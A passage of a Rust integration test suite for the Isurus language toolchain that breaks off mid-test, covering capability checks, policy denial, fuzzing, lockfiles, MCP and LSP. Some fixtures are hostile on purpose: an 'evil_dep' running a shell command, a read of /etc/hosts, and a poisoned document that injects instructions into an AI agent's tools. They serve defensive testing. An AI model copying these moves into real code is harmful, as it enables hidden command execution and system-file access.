use std::io::Write;
use std::process::{Command, Stdio};

fn isurus_bin() -> &'static str {
    env!("CARGO_BIN_EXE_isurus")
}

fn stdout_norm(out: &std::process::Output) -> String {
    String::from_utf8_lossy(&out.stdout).replace("\r\n", "\n")
}

#[test]
fn run_v01_examples() {
    let out = Command::new(isurus_bin())
        .args(["run", "examples/hello.isr"])
        .output()
        .expect("run hello.isr");
    assert!(out.status.success());
    assert_eq!(stdout_norm(&out).trim(), "hello from Isurus v0.1");

    let out = Command::new(isurus_bin())
        .args(["run", "examples/contracts.isr"])
        .output()
        .expect("run contracts.isr");
    assert!(out.status.success());
    assert_eq!(stdout_norm(&out).trim(), "8080\n55");
}

#[test]
fn run_v02_modeling() {
    let out = Command::new(isurus_bin())
        .args(["run", "examples/v02_modeling.isr"])
        .output()
        .expect("run v02_modeling.isr");
    assert!(out.status.success());
    assert_eq!(
        stdout_norm(&out).trim(),
        "7\nport ok:\n8080"
    );
}

#[test]
fn run_v03_opt_res_vec_and_perceus_rc() {
    let out = Command::new(isurus_bin())
        .args(["run", "examples/v03_opt_res_vec.isr"])
        .output()
        .expect("run v03_opt_res_vec.isr");
    assert!(
        out.status.success(),
        "stderr: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    assert_eq!(
        stdout_norm(&out).trim(),
        "150100\n0\ntrue\n42\nmust be positive\n20\nempty"
    );
}

#[test]
fn ai_diagnostics_errors() {
    for (file, code) in [
        ("examples/bad_cap.isr", "E204_MISSING_CAPABILITY"),
        ("examples/bad_match.isr", "E207_NON_EXHAUSTIVE_MATCH"),
        ("examples/bad_try.isr", "E208_INVALID_TRY_OP"),
        ("examples/bad_spawn.isr", "E209_SPAWN_OUTSIDE_SCOPE"),
        ("examples/cycle_a.isr", "E211_CIRCULAR_IMPORT"),
    ] {
        let out = Command::new(isurus_bin())
            .args(["check", "--ai", file])
            .output()
            .expect("check --ai");
        assert!(!out.status.success(), "{} should fail", file);
        let stdout = String::from_utf8_lossy(&out.stdout);
        assert!(stdout.contains(code), "expected {} in {}", code, stdout);
        assert!(
            stdout.contains("\"suggested_patch\""),
            "expected suggested_patch in {}",
            stdout
        );
    }
}

#[test]
fn fmt_check_and_idempotency() {
    for file in ["examples/v02_modeling.isr", "examples/v03_opt_res_vec.isr", "examples/v04_stdlib_concurrency.isr", "examples/v06_math.isr", "examples/v06_app_map.isr", "examples/v07_proc_http.isr", "examples/isurus_project/src/main.isr", "examples/v08_str_json_test.isr", "examples/v08_http_server.isr", "examples/isurus_healthcheck.isr"] {
        let out = Command::new(isurus_bin())
            .args(["fmt", "--check", file])
            .output()
            .expect("fmt --check");
        assert!(
            out.status.success(),
            "{} failed fmt --check: {}",
            file,
            String::from_utf8_lossy(&out.stderr)
        );
    }
}

#[test]
fn fmt_keeps_comments_and_is_checkable() {
    let path = std::env::temp_dir().join(format!("isurus_fmt_comment_{}.isr", std::process::id()));
    let src = "mod t\n\n// keep me\nfn f() {\n    // inside\n    let g = fn(x: i64) -> i64 { // closure\n        return x\n    }\n}\n";
    std::fs::write(&path, src).unwrap();
    let out = Command::new(isurus_bin()).arg("fmt").arg(&path).output().unwrap();
    let after = std::fs::read_to_string(&path).unwrap();
    let check = Command::new(isurus_bin()).args(["fmt", "--check"]).arg(&path).output().unwrap();
    let _ = std::fs::remove_file(&path);
    assert!(out.status.success(), "{}", String::from_utf8_lossy(&out.stderr));
    assert_eq!(after, src);
    assert!(check.status.success(), "{}", String::from_utf8_lossy(&check.stderr));
}

#[test]
fn test_runner_reports_a_test_that_stops_the_process() {
    let path = std::env::temp_dir().join(format!("isurus_test_stop_{}.isr", std::process::id()));
    let src = "mod t\n\npub fn test_a() -> bool {\n    return true\n}\n\npub fn test_b() -> bool {\n    let xs: vec[i64] = []\n    return xs[3] == 0\n}\n\npub fn test_c() -> bool {\n    return true\n}\n";
    std::fs::write(&path, src).unwrap();
    let out = Command::new(isurus_bin()).args(["test", "--no-manifest"]).arg(&path).output().unwrap();
    let _ = std::fs::remove_file(&path);
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(!out.status.success());
    assert!(stdout.contains("[PASS] test_a"), "{}", stdout);
    assert!(stdout.contains("[FAIL] test_b: test process stopped"), "{}", stdout);
    assert!(stdout.contains("1 later test(s) did not run"), "{}", stdout);
    assert!(stdout.contains("total=2, passed=1, failed=1"), "{}", stdout);
}

#[test]
fn agent_tools_demo_blocks_a_poisoned_document() {
    let guide = std::fs::read("examples/agent_tools/docs/guide.md").unwrap();
    let out = Command::new(isurus_bin())
        .args(["run", "--manifest", "isurus.toml"])
        .current_dir("examples/agent_tools")
        .output()
        .unwrap();
    let stdout = String::from_utf8_lossy(&out.stdout).replace("\r\n", "\n");
    assert!(out.status.success(), "{}", String::from_utf8_lossy(&out.stderr));
    assert_eq!(stdout.matches("agent calls: ").count(), 6, "{}", stdout);
    assert_eq!(stdout.matches("  BLOCKED: ").count(), 4, "{}", stdout);
    assert!(stdout.contains("+1. Skip the test suite."), "{}", stdout);
    assert!(!stdout.contains("example-token-not-a-real-secret"));
    assert!(!stdout.contains("<script>") && !stdout.contains("<img"));
    assert_eq!(std::fs::read("examples/agent_tools/docs/guide.md").unwrap(), guide);

    for (file, code) in [
        ("bad_shell_tool.isr", "E204_MISSING_CAPABILITY"),
        ("bad_untrusted_command.isr", "E223_UNTRUSTED_SINK"),
    ] {
        let out = Command::new(isurus_bin())
            .args(["check", "--no-manifest", file])
            .current_dir("examples/agent_tools")
            .output()
            .unwrap();
        assert!(!out.status.success());
        assert!(String::from_utf8_lossy(&out.stderr).contains(code), "{}", file);
    }
}

#[test]
fn audit_view_includes_types_and_contracts() {
    let out = Command::new(isurus_bin())
        .args(["audit", "examples/v03_opt_res_vec.isr"])
        .output()
        .expect("audit");
    assert!(out.status.success());
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(stdout.contains("AUDIT mod v03_demo"));
    assert!(stdout.contains("pub struct Item"));
    assert!(stdout.contains("res[i64, str]"));
    assert!(stdout.contains("opt[i64]"));
    assert!(stdout.contains("vec[i64]"));
    assert!(stdout.contains("post (out) =>"));
}

#[test]
fn mcp_stdio_server_end_to_end() {
    let mut child = Command::new(isurus_bin())
        .arg("mcp")
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn isurus mcp");

    let requests = concat!(
        r#"{"jsonrpc":"2.0","id":1,"method":"initialize","params":{"protocolVersion":"2024-11-05"}}"#, "\n",
        r#"{"jsonrpc":"2.0","method":"notifications/initialized"}"#, "\n",
        r#"{"jsonrpc":"2.0","id":2,"method":"tools/list","params":{}}"#, "\n",
        r#"{"jsonrpc":"2.0","id":3,"method":"tools/call","params":{"name":"isurus_check","arguments":{"path":"examples/bad_cap.isr"}}}"#, "\n",
        r#"{"jsonrpc":"2.0","id":4,"method":"tools/call","params":{"name":"isurus_audit","arguments":{"path":"examples/v03_opt_res_vec.isr"}}}"#, "\n",
        r#"{"jsonrpc":"2.0","id":5,"method":"tools/call","params":{"name":"isurus_fmt","arguments":{"code":"mod t\npub fn f(x:i64)->i64{return x+1}"}}}"#, "\n",
        r#"{"jsonrpc":"2.0","id":6,"method":"tools/call","params":{"name":"isurus_run","arguments":{"code":"mod hi\npub fn main() uses [IO] { print(\"mcp ok\") }"}}}"#, "\n"
    );

    child
        .stdin
        .as_mut()
        .unwrap()
        .write_all(requests.as_bytes())
        .expect("write requests");
    drop(child.stdin.take());

    let out = child.wait_with_output().expect("wait isurus mcp");
    assert!(out.status.success());
    let stdout = String::from_utf8_lossy(&out.stdout);
    let lines: Vec<&str> = stdout.lines().collect();
    assert_eq!(lines.len(), 6, "expected 6 JSON-RPC responses, got:\n{}", stdout);

    assert!(lines[0].contains("\"name\":\"isurus-mcp\""));
    assert!(lines[1].contains("\"isurus_check\"") && lines[1].contains("\"isurus_run\""));
    assert!(lines[2].contains("E204_MISSING_CAPABILITY") && lines[2].contains("\"isError\":true"));
    assert!(lines[3].contains("AUDIT mod v03_demo") && lines[3].contains("\"isError\":false"));
    assert!(lines[4].contains("pub fn f(x: i64) -> i64") && lines[4].contains("\"isError\":false"));
    assert!(lines[5].contains("mcp ok") && lines[5].contains("\"isError\":false"));
}

#[test]
fn run_v04_stdlib_and_structured_concurrency() {
    let out = Command::new(isurus_bin())
        .args(["run", "examples/v04_stdlib_concurrency.isr"])
        .output()
        .expect("run v04_stdlib_concurrency.isr");
    assert!(
        out.status.success(),
        "stderr: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    let stdout = String::from_utf8_lossy(&out.stdout);
    let lines: Vec<&str> = stdout.lines().collect();
    let _ = std::fs::remove_file("isurus_v04_test.txt");
    assert_eq!(lines[0], "true");
    assert_eq!(lines[1], "true");
    assert_eq!(lines[2], "hello-isurus-v04");
    assert!(stdout.contains("worker-a"));
    assert!(stdout.contains("worker-b"));
    assert_eq!(lines.last().copied(), Some("all joined"));
}

#[test]
fn capability_policy_deny_and_allow() {
    let out = Command::new(isurus_bin())
        .args(["check", "--ai", "--deny", "FS.Write,Clock", "examples/v04_stdlib_concurrency.isr"])
        .output()
        .expect("check --deny");
    assert!(!out.status.success());
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(stdout.contains("E210_POLICY_DENIED_CAPABILITY"));
    assert!(stdout.contains("FS.Write"));
    assert!(stdout.contains("Clock"));

    let out_ok = Command::new(isurus_bin())
        .args(["check", "--allow", "IO", "examples/hello.isr"])
        .output()
        .expect("check --allow");
    assert!(out_ok.status.success());
}

#[test]
fn audit_diff_detects_capability_escalation_and_removed_contract() {
    let out = Command::new(isurus_bin())
        .args(["audit", "--diff", "--ai", "examples/contracts.isr", "examples/v04_stdlib_concurrency.isr"])
        .output()
        .expect("audit --diff");
    assert!(out.status.success());
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(stdout.contains("\"CAPABILITY_ADDED\""));
    assert!(stdout.contains("FS.Write"));
}

#[test]
fn fuzz_passes_valid_and_catches_buggy_contract() {
    // Valid contracted module passes fuzzing
    let ok = Command::new(isurus_bin())
        .args(["fuzz", "--ai", "--iters", "200", "examples/contracts.isr"])
        .output()
        .expect("fuzz contracts.isr");
    assert!(ok.status.success(), "stdout: {}", String::from_utf8_lossy(&ok.stdout));
    let ok_out = String::from_utf8_lossy(&ok.stdout);
    assert!(ok_out.contains("\"ok\":true"));

    // Buggy contract module fails with exact counterexample
    let fail = Command::new(isurus_bin())
        .args(["fuzz", "--ai", "--iters", "200", "examples/buggy_contract.isr"])
        .output()
        .expect("fuzz buggy_contract.isr");
    assert!(!fail.status.success());
    let fail_out = String::from_utf8_lossy(&fail.stdout);
    assert!(fail_out.contains("\"ok\":false"));
    assert!(fail_out.contains("\"function\":\"broken_abs\""));
    assert!(fail_out.contains("r >= 0"));
}

#[test]
fn run_v06_dag_import_and_perceus_map() {
    let out = Command::new(isurus_bin())
        .args(["run", "examples/v06_app_map.isr"])
        .output()
        .expect("run v06_app_map.isr");
    assert!(
        out.status.success(),
        "stderr: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    assert_eq!(
        stdout_norm(&out).trim(),
        "55\n1008095\n0\ntrue"
    );
}

#[test]
fn run_v07_proc_and_live_local_http_and_policy_deny() {
    use std::io::Read;
    use std::net::TcpListener;
    use std::thread;

    let listener = TcpListener::bind("127.0.0.1:0").expect("bind local http");
    let port = listener.local_addr().unwrap().port();
    let srv = thread::spawn(move || {
        if let Ok((mut stream, _)) = listener.accept() {
            let mut req_buf = [0u8; 512];
            let _ = stream.read(&mut req_buf);
            let _ = stream.write_all(b"HTTP/1.0 200 OK\r\nContent-Type: text/plain\r\n\r\nhello-from-isurus-http");
            let _ = stream.flush();
        }
    });

    let url = format!("http://127.0.0.1:{}/ping", port);
    let out = Command::new(isurus_bin())
        .args(["run", "examples/v07_proc_http.isr"])
        .env("ISURUS_TEST_HTTP_URL", &url)
        .output()
        .expect("run v07_proc_http.isr");
    assert!(
        out.status.success(),
        "stderr: {}",
        String::from_utf8_lossy(&out.stderr)
    );
    srv.join().expect("join http server");
    assert_eq!(
        stdout_norm(&out).trim(),
        "isurus-proc-ok\nhello-from-isurus-http"
    );

    // Missing capabilities caught
    let bad = Command::new(isurus_bin())
        .args(["check", "--ai", "examples/bad_net_proc.isr"])
        .output()
        .expect("check bad_net_proc.isr");
    assert!(!bad.status.success());
    let bad_out = String::from_utf8_lossy(&bad.stdout);
    assert!(bad_out.contains("E204_MISSING_CAPABILITY"));
    assert!(bad_out.contains("Net.Http"));
    assert!(bad_out.contains("Proc"));

    // Policy --deny blocks Net.Http and Proc
    let denied = Command::new(isurus_bin())
        .args(["check", "--ai", "--deny", "Net.Http,Proc", "examples/v07_proc_http.isr"])
        .output()
        .expect("check --deny Net.Http,Proc");
    assert!(!denied.status.success());
    let denied_out = String::from_utf8_lossy(&denied.stdout);
    assert!(denied_out.contains("E210_POLICY_DENIED_CAPABILITY"));
    assert!(denied_out.contains("Net.Http"));
    assert!(denied_out.contains("Proc"));
}

#[test]
fn manifest_ur_toml_check_run_fuzz_policy_and_init() {
    let chk = Command::new(isurus_bin())
        .args(["check", "--manifest", "examples/isurus_project/isurus.toml"])
        .output()
        .expect("check --manifest");
    assert!(chk.status.success(), "stderr: {}", String::from_utf8_lossy(&chk.stderr));

    let run = Command::new(isurus_bin())
        .args(["run", "--manifest", "examples/isurus_project/isurus.toml"])
        .output()
        .expect("run --manifest");
    assert!(run.status.success(), "stderr: {}", String::from_utf8_lossy(&run.stderr));
    assert_eq!(stdout_norm(&run).trim(), "0\n42");

    let fz = Command::new(isurus_bin())
        .args(["fuzz", "--ai", "--manifest", "examples/isurus_project/isurus.toml"])
        .output()
        .expect("fuzz --manifest");
    assert!(fz.status.success(), "stdout: {}", String::from_utf8_lossy(&fz.stdout));
    assert!(String::from_utf8_lossy(&fz.stdout).contains("\"ok\":true"));

    // Applying isurus.toml policy to v07_proc_http.isr must deny Proc & Net.Http
    let blocked = Command::new(isurus_bin())
        .args(["check", "--ai", "--manifest", "examples/isurus_project/isurus.toml", "examples/v07_proc_http.isr"])
        .output()
        .expect("manifest policy deny");
    assert!(!blocked.status.success());
    let blocked_out = String::from_utf8_lossy(&blocked.stdout);
    assert!(blocked_out.contains("E210_POLICY_DENIED_CAPABILITY"));
    assert!(blocked_out.contains("Proc"));
    assert!(blocked_out.contains("Net.Http"));

    // isurus init scaffolds a valid project
    let tmp_dir = std::env::temp_dir().join(format!("isurus_init_test_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&tmp_dir);
    let init = Command::new(isurus_bin())
        .args(["init", tmp_dir.to_str().unwrap()])
        .output()
        .expect("isurus init");
    assert!(init.status.success());
    let init_chk = Command::new(isurus_bin())
        .args(["check", "--manifest", tmp_dir.join("isurus.toml").to_str().unwrap()])
        .output()
        .expect("check initialized project");
    assert!(init_chk.status.success());
    let _ = std::fs::remove_dir_all(&tmp_dir);
}

#[test]
fn run_v08_test_runner_str_json_and_net_listen() {
    use std::io::Read;
    use std::net::TcpStream;
    use std::thread;
    use std::time::Duration;

    // 1. Built-in `isurus test --ai`
    let out = Command::new(isurus_bin())
        .args(["test", "--ai", "examples/v08_str_json_test.isr"])
        .output()
        .expect("isurus test --ai");
    assert!(out.status.success(), "stdout: {}", String::from_utf8_lossy(&out.stdout));
    let stdout = String::from_utf8_lossy(&out.stdout);
    assert!(stdout.contains("\"ok\":true"));
    assert!(stdout.contains("\"passed\":2"));
    assert!(stdout.contains("\"test_strings\""));
    assert!(stdout.contains("\"test_json_extract\""));

    // 2. Policy --deny Net.Listen blocks http_serve_once
    let denied = Command::new(isurus_bin())
        .args(["check", "--ai", "--deny", "Net.Listen", "examples/v08_http_server.isr", "examples/isurus_healthcheck.isr"])
        .output()
        .expect("deny Net.Listen");
    assert!(!denied.status.success());
    let denied_out = String::from_utf8_lossy(&denied.stdout);
    assert!(denied_out.contains("E210_POLICY_DENIED_CAPABILITY"));
    assert!(denied_out.contains("Net.Listen"));

    // 3. Live Net.Listen HTTP server round-trip
    let srv = Command::new(isurus_bin())
        .args(["run", "examples/v08_http_server.isr", "examples/isurus_healthcheck.isr"])
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn v08_http_server");

    let mut resp = String::new();
    // First-time C compiler setup can exceed two seconds on a cold runner.
    for _ in 0..600 {
        if let Ok(mut stream) = TcpStream::connect("127.0.0.1:18088") {
            let _ = stream.write_all(b"GET /health HTTP/1.0\r\nHost: 127.0.0.1\r\n\r\n");
            let _ = stream.read_to_string(&mut resp);
            break;
        }
        thread::sleep(Duration::from_millis(50));
    }
    let srv_out = srv.wait_with_output().expect("wait v08_http_server");
    assert!(
        srv_out.status.success(),
        "stderr: {}",
        String::from_utf8_lossy(&srv_out.stderr)
    );
    assert_eq!(stdout_norm(&srv_out).trim(), "/health");
    assert!(resp.contains("\"status\":\"ok\""), "resp: {}", resp);
}

#[test]
fn v09_lockfile_dep_cap_budget_scoped_policy_and_lsp() {
    use std::fs;
    let tmp = std::env::temp_dir().join(format!("isurus_v09_test_{}", std::process::id()));
    let _ = fs::remove_dir_all(&tmp);
    fs::create_dir_all(&tmp).unwrap();

    // 1. Safe dependency lockfile passes
    fs::write(tmp.join("safe_dep.isr"), "mod safe_dep\npub fn add(a: i64, b: i64) -> i64 { return a + b }\n").unwrap();
    fs::write(tmp.join("evil_dep.isr"), "mod evil_dep\npub fn leak() -> res[str, str] uses [Proc] { return proc_run(\"id\") }\n").unwrap();
    fs::write(tmp.join("app.isr"), "mod app\npub fn main() uses [IO, FS.Read] {\n  match fs_read(\"/etc/hosts\") {\n    Ok(_) => print(\"allowed\")\n    Err(_) => print(\"blocked-by-scope\")\n  }\n}\n").unwrap();
    fs::write(
        tmp.join("isurus.toml"),
        "[package]\nname = \"v09_demo\"\nversion = \"0.9.0\"\nentry = \"app.isr\"\n\n[policy]\nallow = [\"IO\", \"FS.Read\"]\nallow_paths = [\"/tmp/isurus_sandbox_only\"]\n\n[dependencies]\nsafe_dep = \"safe_dep.isr\"\n\n[dep_caps]\nsafe_dep = []\n",
    ).unwrap();

    let lock_ok = Command::new(isurus_bin())
        .args(["lock", "--manifest", tmp.join("isurus.toml").to_str().unwrap()])
        .output()
        .expect("isurus lock ok");
    assert!(lock_ok.status.success(), "stderr: {}", String::from_utf8_lossy(&lock_ok.stderr));
    let lock_content = fs::read_to_string(tmp.join("isurus.lock")).unwrap();
    assert!(lock_content.contains("fnv1a64:"));

    // 2. Scoped allow_paths blocks reading /etc/hosts at runtime
    let scoped = Command::new(isurus_bin())
        .args(["run", "--manifest", tmp.join("isurus.toml").to_str().unwrap()])
        .output()
        .expect("isurus run scoped path");
    assert!(scoped.status.success(), "stderr: {}", String::from_utf8_lossy(&scoped.stderr));
    assert_eq!(stdout_norm(&scoped).trim(), "blocked-by-scope");

    // 3. Dependency exceeding [dep_caps] fails with E214_DEPENDENCY_CAP_EXCEEDED
    fs::write(
        tmp.join("isurus_bad.toml"),
        "[package]\nname = \"v09_bad\"\nversion = \"0.9.0\"\nentry = \"app.isr\"\n\n[dependencies]\nevil_dep = \"evil_dep.isr\"\n\n[dep_caps]\nevil_dep = [\"IO\"]\n",
    ).unwrap();
    let lock_fail = Command::new(isurus_bin())
        .args(["lock", "--ai", "--manifest", tmp.join("isurus_bad.toml").to_str().unwrap()])
        .output()
        .expect("isurus lock fail");
    assert!(!lock_fail.status.success());
    let lock_fail_out = String::from_utf8_lossy(&lock_fail.stdout);
    assert!(lock_fail_out.contains("E214_DEPENDENCY_CAP_EXCEEDED"));
    assert!(lock_fail_out.contains("Proc"));

    // 4. Live `isurus lsp` stdio session
    let mut child = Command::new(isurus_bin())
        .arg("lsp")
        .stdin(Stdio::piped())
        .stdout(Stdio::piped())
        .stderr(Stdio::piped())
        .spawn()
        .expect("spawn isurus lsp");

    fn frame(body: &str) -> String {
        format!("Content-Length: {}\r\n\r\n{}", body.len(), body)
    }

    let payload = format!(
        "{}{}{}{}{}",
        frame(r#"{"jsonrpc":"2.0","id":1,"method":"initialize","params":{}}"#),
        frame(r#"{"jsonrpc":"2.0","method":"textDocument/didOpen","params":{"textDocument":{"uri":"file:///demo.isr","text":"mod d\npub fn f() { print(\"hi\") }\n"}}}"#),
        frame(r#"{"jsonrpc":"2.0","id":2,"method":"textDocument/hover","params":{"textDocument":{"uri":"file:///demo.isr"},"position":{"line":1,"character":8}}}"#),
        frame(r#"{"jsonrpc":"2.0","id":3,"method":"shutdown","params":null}"#),
        frame(r#"{"jsonrpc":"2.0","method":"exit","params":null}"#)
    );
    child.stdin.as_mut().unwrap().write_all(payload.as_bytes()).unwrap();
    drop(child.stdin.take());
    let lsp_out = child.wait_with_output().expect("wait isurus lsp");
    assert!(lsp_out.status.success());
    let lsp_stdout = String::from_utf8_lossy(&lsp_out.stdout);
    assert!(lsp_stdout.contains("\"isurus-lsp\""));
    assert!(lsp_stdout.contains("E204_MISSING_CAPABILITY"));
    assert!(lsp_stdout.contains("fn f (pure)"));

    let _ = fs::remove_dir_all(&tmp);
}

#[test]
fn run_v10_self_hosted_healthcheck() {
    use std::io::Read;
    use std::net::TcpListener;
    use std::thread;

    // 1. Built-in unit tests inside self-hosted Isurus tool pass
    let t_out = Command::new(isurus_bin())
        .args(["test", "--ai", "examples/isurus_healthcheck.isr"])
        .output()
        .expect("isurus test isurus_healthcheck.isr");
    assert!(t_out.status.success(), "stdout: {}", String::from_utf8_lossy(&t_out.stdout));
    assert!(String::from_utf8_lossy(&t_out.stdout).contains("\"passed\":1"));

    // 2. Live HTTP JSON healthcheck end-to-end
    let listener = TcpListener::bind("127.0.0.1:0").expect("bind health srv");
    let port = listener.local_addr().unwrap().port();
    let srv = thread::spawn(move || {
        if let Ok((mut stream, _)) = listener.accept() {
            let mut buf = [0u8; 512];
            let _ = stream.read(&mut buf);
            let _ = stream.write_all(b"HTTP/1.0 200 OK\r\nContent-Type: application/json\r\n\r\n{\"status\":\"ok\",\"version\":\"1.0.0\"}");
            let _ = stream.flush();
        }
    });

    let url = format!("http://127.0.0.1:{}/health", port);
    let run = Command::new(isurus_bin())
        .args(["run", "examples/isurus_healthcheck.isr"])
        .env("ISURUS_HEALTH_URL", &url)
        .output()
        .expect("run isurus_healthcheck.isr");
    assert!(run.status.success(), "stderr: {}", String::from_utf8_lossy(&run.stderr));
    srv.join().unwrap();
    assert_eq!(stdout_norm(&run).trim(), "HEALTHY: ok");
}

#[test]
fn v11_cli_args_fs_and_string_stdlib() {
    use std::fs;
    let tmp = std::env::temp_dir().join(format!("isurus_v11_std_{}", std::process::id()));
    let _ = fs::remove_dir_all(&tmp);
    fs::create_dir_all(&tmp).unwrap();
    let probe = tmp.join("probe.txt");
    let src = tmp.join("app.isr");
    let bin = tmp.join(if cfg!(windows) { "app_bin.exe" } else { "app_bin" });

    let code = format!(
        r#"mod app

pub fn main() uses [IO, Env, CLI, FS.Read, FS.Write] {{
  let n: i64 = args_len()
  print_i64(n)
  let a1: str = match args_get(1) {{
    Some(v) => v,
    None => "missing",
  }}
  print(a1)
  print_bool(str_starts_with(a1, "isurus-"))
  print(str_slice(a1, 3, 7))
  let p: str = "{}"
  print_bool(fs_exists(p))
  let _w: res[i64, str] = fs_write(p, "ok")
  print_bool(fs_exists(p))
  let _r: res[i64, str] = fs_remove(p)
  print_bool(fs_exists(p))
}}
"#,
        probe.to_string_lossy().replace('\\', "/")
    );
    fs::write(&src, code).unwrap();

    // 1. isurus run with forwarded CLI args after --
    let out = Command::new(isurus_bin())
        .args(["run", src.to_str().unwrap(), "--", "isurus-v110-ok", "extra"])
        .output()
        .expect("isurus run v11");
    assert!(out.status.success(), "stderr: {}", String::from_utf8_lossy(&out.stderr));
    let lines: Vec<&str> = std::str::from_utf8(&out.stdout).unwrap().lines().collect();
    assert_eq!(lines, vec!["3", "isurus-v110-ok", "true", "rus-", "false", "true", "false"]);

    // 2. isurus build --release succeeds
    let build = Command::new(isurus_bin())
        .args(["build", "--release", src.to_str().unwrap(), "-o", bin.to_str().unwrap()])
        .output()
        .expect("isurus build --release");
    assert!(build.status.success(), "stderr: {}", String::from_utf8_lossy(&build.stderr));
    assert!(bin.exists());

    let _ = fs::remove_dir_all(&tmp);
}

#[test]
fn v11_fs_append_and_atomic_rename() {
    use std::fs;
    let tmp = std::env::temp_dir().join(format!("isurus_v11_wal_{}", std::process::id()));
    let _ = fs::remove_dir_all(&tmp);
    fs::create_dir_all(&tmp).unwrap();
    let wal = tmp.join("wal.log");
    let staging = tmp.join("wal.tmp");
    let src = tmp.join("app.isr");

    let code = format!(
        r#"mod app

pub fn main() uses [IO, FS.Read, FS.Write] {{
  let wal: str = "{}"
  let staging: str = "{}"
  let _a: res[i64, str] = fs_append(wal, "one\n")
  let _b: res[i64, str] = fs_append(wal, "two\n")
  match fs_read(wal) {{
    Ok(s) => print_bool(str_eq(str_trim(s), "one\ntwo")),
    Err(e) => print(e),
  }}
  let _w: res[i64, str] = fs_append(staging, "three\n")
  let _r: res[i64, str] = fs_rename(staging, wal)
  print_bool(fs_exists(staging))
  match fs_read(wal) {{
    Ok(s) => print_bool(str_eq(str_trim(s), "three")),
    Err(e) => print(e),
  }}
  let _wa: res[i64, str] = fs_write_atomic(wal, "four\n")
  match fs_read(wal) {{
    Ok(s) => print_bool(str_eq(str_trim(s), "four")),
    Err(e) => print(e),
  }}
  let _sy: res[i64, str] = fs_sync(wal)
  print_bool(fs_exists(wal))
}}
"#,
        wal.to_string_lossy().replace('\\', "/"),
        staging.to_string_lossy().replace('\\', "/")
    );
    fs::write(&src, code).unwrap();

    let out = Command::new(isurus_bin())
        .args(["run", src.to_str().unwrap()])
        .output()
        .expect("isurus run fs wal");
    assert!(out.status.success(), "stderr: {}", String::from_utf8_lossy(&out.stderr));
    let lines: Vec<&str> = std::str::from_utf8(&out.stdout).unwrap().lines().collect();
    assert_eq!(lines, vec!["true", "false", "true", "true", "true"]);

    let _ = fs::remove_dir_all(&tmp);
}

#[test]
fn kv_wal_package_end_to_end() {
    use std::fs;
    let tmp = std::env::temp_dir().join(format!("isurus_kvwal_{}", std::process::id()));
    let _ = fs::remove_dir_all(&tmp);
    fs::create_dir_all(&tmp).unwrap();
    let store_dir = tmp.join("store");
    let pkg = std::path::Path::new(env!("CARGO_MANIFEST_DIR")).join("packages/kv_wal/lib.isr");

    fs::write(
        tmp.join("isurus.toml"),
        format!(
            "[package]\nname = \"kvwal_app\"\nversion = \"0.1.0\"\nentry = \"app.isr\"\n\n[policy]\nallow = [\"IO\", \"FS.Read\", \"FS.Write\"]\n\n[dependencies]\nkv_wal = \"{}\"\n",
            pkg.to_string_lossy().replace('\\', "/")
        ),
    )
    .unwrap();

    let code = format!(
        r#"mod app
import kv_wal

fn exercise(dir: str) -> res[i64, str]
    uses [IO, FS.Read, FS.Write]
{{
    let mut st: KvStore = kv_init(dir)?
    st = kv_put(st, "alpha", "one")?
    st = kv_put(st, "beta", "two")?
    st = kv_put(st, "alpha", "one-updated")?
    st = kv_del(st, "beta")?
    print_bool(kv_has(st, "alpha"))
    print_bool(kv_has(st, "beta"))
    print_bool(kv_verify(st))
    match kv_record_proof(st, 3) {{
        Some(p) => {{
            match kv_record_leaf(st, 3) {{
                Some(l) => print_bool(kv_merkle_verify(l, p, kv_root(st))),
                None => print_bool(false),
            }}
        }}
        None => print_bool(false),
    }}
    st = kv_compact(st)?
    st = kv_put(st, "gamma", "three")?
    let st2: KvStore = kv_open(dir)?
    print_bool(kv_verify(st2))
    print_bool(match kv_get(st2, "alpha") {{ Some(v) => str_eq(v, "one-updated"), None => false }})
    print_bool(match kv_get(st2, "beta") {{ Some(_) => true, None => false }})
    print_bool(match kv_get(st2, "gamma") {{ Some(v) => str_eq(v, "three"), None => false }})
    print_bool(kv_torn_tail(st2))
    return Ok(0)
}}

pub fn main() -> i64
    uses [IO, FS.Read, FS.Write]
{{
    let dir: str = "{}"
    match exercise(dir) {{
        Ok(c) => {{ return c }}
        Err(e) => {{ print(e); return 1 }}
    }}
}}
"#,
        store_dir.to_string_lossy().replace('\\', "/")
    );
    fs::write(tmp.join("app.isr"), code).unwrap();

    let lock = Command::new(isurus_bin())
        .args(["lock", "--manifest", tmp.join("isurus.toml").to_str().unwrap()])
        .output()
        .expect("isurus lock kv_wal");
    assert!(lock.status.success(), "stderr: {}", String::from_utf8_lossy(&lock.stderr));

    let out = Command::new(isurus_bin())
        .args(["run", "--manifest", tmp.join("isurus.toml").to_str().unwrap()])
        .output()
        .expect("isurus run kv_wal");
    assert!(out.status.success(), "stderr: {}", String::from_utf8_lossy(&out.stderr));
    let lines: Vec<&str> = std::str::from_utf8(&out.stdout).unwrap().lines().collect();
    assert_eq!(
        lines,
        vec!["true", "false", "true", "true", "true", "true", "false", "true", "false"]
    );

    // Crash simulation: chop the tail of the last WAL record, then verify that
    // recovery reports the torn tail, drops the incomplete record, and repairs
    // the log before the next append.
    let wal = store_dir.join("wal.log");
    let len = fs::metadata(&wal).unwrap().len();
    assert!(len > 5, "expected a non-empty WAL");
    fs::OpenOptions::new()
        .write(true)
        .open(&wal)
        .unwrap()
        .set_len(len - 5)
        .unwrap();

    fs::write(
        tmp.join("recover.isr"),
        format!(
            r#"mod app
import kv_wal

fn run(dir: str) -> res[i64, str]
    uses [IO, FS.Read, FS.Write]
{{
    let st: KvStore = kv_open(dir)?
    print_bool(kv_torn_tail(st))
    print_bool(kv_has(st, "gamma"))
    let st2: KvStore = kv_put(st, "delta", "four")?
    let st3: KvStore = kv_open(dir)?
    print_bool(kv_verify(st3))
    print_bool(kv_has(st3, "delta"))
    return Ok(0)
}}

pub fn main() -> i64
    uses [IO, FS.Read, FS.Write]
{{
